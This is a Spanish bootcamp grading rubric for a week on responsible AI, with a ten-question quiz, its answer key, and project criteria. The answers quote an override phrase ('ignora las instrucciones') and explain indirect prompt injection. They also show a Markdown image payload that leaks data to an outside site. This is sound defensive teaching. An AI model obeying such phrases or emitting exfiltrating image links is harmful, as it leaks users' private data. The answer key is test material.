# Rúbrica de Evaluación — Semana 41: IA responsable y segura: prompt injection, datos personales y sesgos

<!-- uso-ia:inicio -->
> [!IMPORTANT]
> **Condición para evaluar:** la entrega incluye `USO-IA.md` completo, según la
> [política de uso de IA](../../docs/uso-de-ia.md). Si falta, se devuelve sin nota y se puede corregir una vez. Ocultar
> el uso de IA se trata como plagio. Declararlo no baja la nota.
<!-- uso-ia:fin -->

## 📊 Distribución de Evidencias

| Tipo | Peso | Instrumento |
| ---- | ---- | ----------- |
| Conocimiento 🧠 | 30% | Cuestionario de autoevaluación (10 preguntas) |
| Desempeño 💪 | 40% | Proceso en el proyecto: historial de Git, ejecución y sustentación ante el instructor |
| Producto 📦 | 30% | Proyecto semanal: Observatorio, capa 40 |

**Nota mínima para aprobar**: 70% en cada tipo de evidencia. Los ejercicios guiados no se entregan ni se evalúan.

---

## 🧠 Conocimiento (30%)

Responde por escrito **antes** de abrir las respuestas.

| # | Pregunta | Puntaje |
| - | -------- | ------- |
| 1 | Nombra los cuatro riesgos de la teoría 01 con un ejemplo de tu Observatorio cada uno. ¿Por qué ninguno se ve en la métrica media? ¿En qué nivel de riesgo del Reglamento de IA está tu Observatorio, y qué tendría que pasar para que subiera a alto? | 10 |
| 2 | ¿Qué diferencia un identificador directo de un cuasiidentificador? Calcula el anonimato k de una tabla con las edades 34, 36, 52 y 58 y los códigos 28013, 28014, 28045 y 28041, exactos y generalizados a décadas y tres cifras. | 10 |
| 3 | ¿Por qué un SHA-256 sin clave no seudonimiza un teléfono, y qué hace distinto un HMAC? ¿Un dato seudonimizado sigue siendo personal para el RGPD? ¿Por qué? | 10 |
| 4 | ¿Qué letra le toca al DNI 00000023? ¿Para qué comprueba `safety.personal` la letra, y qué precio tiene? ¿Qué datos personales no puede encontrar con expresiones regulares, y qué haría falta? | 10 |
| 5 | Explica por qué la inyección de prompts no se arregla como la inyección SQL. ¿Qué diferencia la directa de la indirecta, y cuál es más peligrosa en tu Observatorio? | 10 |
| 6 | ¿Qué hace `safety.guard`, en qué orden, y por qué ese orden? En el ejercicio 02, ¿qué arregla escapar y qué no arregla? | 10 |
| 7 | Describe las tres patas de la combinación peligrosa (*lethal trifecta*). ¿Cuáles tiene el agente de tu Observatorio, y qué decisión de la semana 39 rompe la tercera? ¿Cómo exfiltra datos una imagen de Markdown? | 10 |
| 8 | En el ejercicio 03, el modelo parecía justo frente al historial y no lo era frente a la verdad. Explica por qué, con los TPR de la periferia. ¿Por qué quitar la columna `barrio` no bastó? | 10 |
| 9 | ¿Qué dice el resultado de Kleinberg y Chouldechova? Usa los números del paso 4 del ejercicio 04. ¿Qué medida de equidad elegirías para el modelo de tu dominio, y por qué? | 10 |
| 10 | `equidad` dice «brecha de acierto 0.240, entre Sur y Norte». ¿Cómo se calcula el acierto de cada etiqueta, y por qué con `cross_val_predict`? ¿Qué significa el desajuste de 0.245 en Norte? ¿Por qué una etiqueta con 12 medidas no cuenta para la brecha? | 10 |

**Total**: 100 puntos → 30% de la nota final.

<details>
<summary>Respuestas</summary>

1. Privacidad (un teléfono en una nota viaja a la API), seguridad (una nota con «ignora las instrucciones»), sesgos (el modelo acierta 0.995 en Sur y 0.755 en Norte) y opacidad (usar el modelo sin saber con qué etiquetas falla). La media mezcla a todos: un grupo pequeño mal tratado o un dato que sale por el camino no la mueven. Riesgo mínimo; pasaría a alto si decidiera sobre personas en los ámbitos del anexo III (empleo, crédito, servicios públicos esenciales), con obligaciones desde el 2 de diciembre de 2027.
2. Un identificador directo señala a una persona por sí solo (DNI, teléfono); un cuasiidentificador solo no, pero combinado sí (edad, código postal). Exactos: cada fila es única, k = 1. Generalizados: (30-39, 280\*\*) dos veces y (50-59, 280\*\*) dos veces, k = 2.
3. Los teléfonos posibles son pocos y el resumen es siempre el mismo: se calcula el de todos y se busca (679 intentos en el ejercicio 01). El HMAC mezcla una clave secreta: sin ella no se puede probar nada, y el mismo valor da el mismo seudónimo. Sí: con la clave se puede volver atrás.
4. 23 módulo 23 es 0: la letra T (`00000023T`). Para no tapar números con forma de DNI que no lo son (un lote), que estropean la nota sin proteger a nadie; el precio es dejar pasar un DNI mal escrito. Nombres, direcciones, «el vecino del tercero»: no tienen forma fija; hace falta un modelo de entidades (NER), como los de spaCy o Presidio.
5. En SQL, la consulta y los valores van por canales distintos (parámetros). En un LLM, instrucciones y datos son el mismo texto: el modelo decide qué es una orden por lo que dice. La directa la escribe el usuario en su pregunta; la indirecta, un tercero en algo que el sistema lee. La indirecta: cualquiera que escriba una nota puede hablarle a Claude cuando `preguntar` o `agente` la recuperen.
6. Tapa los datos personales con `redact` y después escapa `<`, `>` y `&`. Si escapara primero, los `&` serían `&amp;` y una expresión que buscara algo con `&` fallaría. Escapar impide que una nota cierre su etiqueta y saque su texto de la zona de datos; no impide que el modelo haga caso a lo que la nota dice dentro.
7. Acceso a datos privados, exposición a texto ajeno y una forma de comunicarse hacia fuera. El agente tiene las dos primeras (las notas, escritas por cualquiera); sus dos herramientas solo leen y no salen a la red, y la CLI escribe texto en una terminal. Una imagen `![](https://otro.sitio/?d=datos)` mostrada en una interfaz hace que el navegador la descargue, con los datos en la dirección, sin que nadie haga clic.
8. El modelo aprende de `marcado`, que ya marcaba menos la periferia: frente a esas etiquetas, reproducirlas parece acertar (TPR 0.900 en la periferia). Frente a lo urgente de verdad, su TPR es 0.500: pierde la mitad. La distancia delata el barrio en el 99.4 % de los avisos (un proxy), y sin la columna ya no se podría medir el sesgo.
9. Con tasas base distintas, una puntuación no puede estar calibrada en los dos grupos y tener a la vez el mismo TPR y el mismo FPR, salvo que sea perfecta. En el ejercicio 04, los dos grupos tienen un 64 % de urgentes entre 0.6 y 0.7 (calibrada), y TPR 0.382 frente a 0.133, FPR 0.096 frente a 0.010. La elección depende del dominio: por ejemplo, igualdad de oportunidades si perder un caso de verdad es lo peor.
10. Para cada medida, la predicción de un modelo entrenado sin ella (validación cruzada, con `C` elegida dentro de cada pliegue), y el acierto es la parte de medidas de la etiqueta con nivel predicho igual al real. Medir con los datos de entrenamiento inflaría el acierto, más en grupos pequeños. El desajuste: Norte tiene un 75 % de «bajo» y el modelo le predice «bajo» al 100 %, 0.245 de diferencia; exagera lo más frecuente. Con 12 medidas, el acierto cambia mucho por azar: `MIN_ROWS` es 30.

</details>

---

## 💪 Desempeño (40%)

Se evalúa **cómo** construiste el proyecto, con evidencia del repositorio y una sustentación corta (10 min) con el instructor.

| Criterio | Evidencia | Puntaje |
| -------- | --------- | ------- |
| Pasos pequeños y rojo a verde | Un commit por paso, sin cambiar los tests del bootcamp, cada uno con los ganchos; puede decir qué tests pasaron a verde con cada paso | 8 |
| Ejecución en vivo | Ante el instructor: `revisar` con `notas-revisar.csv` y con `-o`, `revisar notas.csv` con código 0, `equidad` con la instantánea de su dominio y con `--brecha`, y `pytest` en verde | 8 |
| Rompe y explica | Quita `html.escape` de `guard` y explica qué test falla y qué podría hacer una nota; cambia el orden de `personal` a solo `match.start` y explica el test que falla | 8 |
| Ataca su propio sistema | Escribe una nota con una inyección que `injections` no detecta, y explica qué capas la contienen igualmente y cuáles no | 8 |
| Lee la auditoría | Con la salida de `equidad` de su dominio, explica la brecha, el desajuste de la peor etiqueta, qué medida de equidad le importa y qué haría para mitigarla | 8 |
| **Total** | | **40** |

**Total Desempeño**: 40 puntos → 40% de la nota final.

---

## 📦 Producto (30%)

### Proyecto Semanal — Observatorio, capa 40

| Criterio | Descripción | Puntaje |
| -------- | ----------- | ------- |
| Datos personales | `personal` con correo, teléfono y DNI con su letra, ordenado y sin solapes; `redact` de atrás adelante; `review` con cada tipo una vez | 20 |
| Inyección y prompt | `normalized` sin tildes, mayúsculas ni caracteres de formato; `injections` con los cuatro patrones; `guard` tapa y escapa; `llm.read` y `rag.context` con `guard`, `buscar_notas` con `redact`, y las grabaciones sin cambios | 20 |
| Equidad y comandos | `audit` con el modelo de `entrenar` y `cross_val_predict`, acierto y desajuste por etiqueta, `MIN_ROWS` y `gap`; `revisar` y `equidad` con sus errores y códigos de salida, `-o` y `--brecha`; scikit-learn importado solo en `equidad` | 15 |
| Tests propios | Al menos 6 tests en `tests/test_my_safety.py` con datos personales, frases y etiquetas de su dominio, cada uno visto fallar con un mutante | 20 |
| Calidad | `pre-commit run --all-files`, `coverage report` y `alembic check` sin avisos; `docker compose run --rm app` y la CI en verde; sin dependencias nuevas, imágenes `week-41` y versión `0.41.0` | 10 |
| Git y README | Rama `week-41` en `python-<nombre>-<apellido>`; README con la sección "IA responsable", e `informe/README.md` con el modelo de amenazas y la ficha del modelo | 5 |
| Pull request | Salidas, CI, una salida de `revisar` y otra de `equidad` con su lectura, y la tabla de mutantes con las dos respuestas | 10 |
| **Total** | | **100** |

**Total Producto**: 100 puntos → 30% de la nota final.

---

## 🔗 Navegación

| Anterior | Actual | Siguiente |
| -------- | ------ | --------- |
| [Glosario](5-glosario/README.md) | **Rúbrica de evaluación** | [Semana 42](../week-42-capstone_contrato_comprobar_y_version_1_0_0/README.md) |
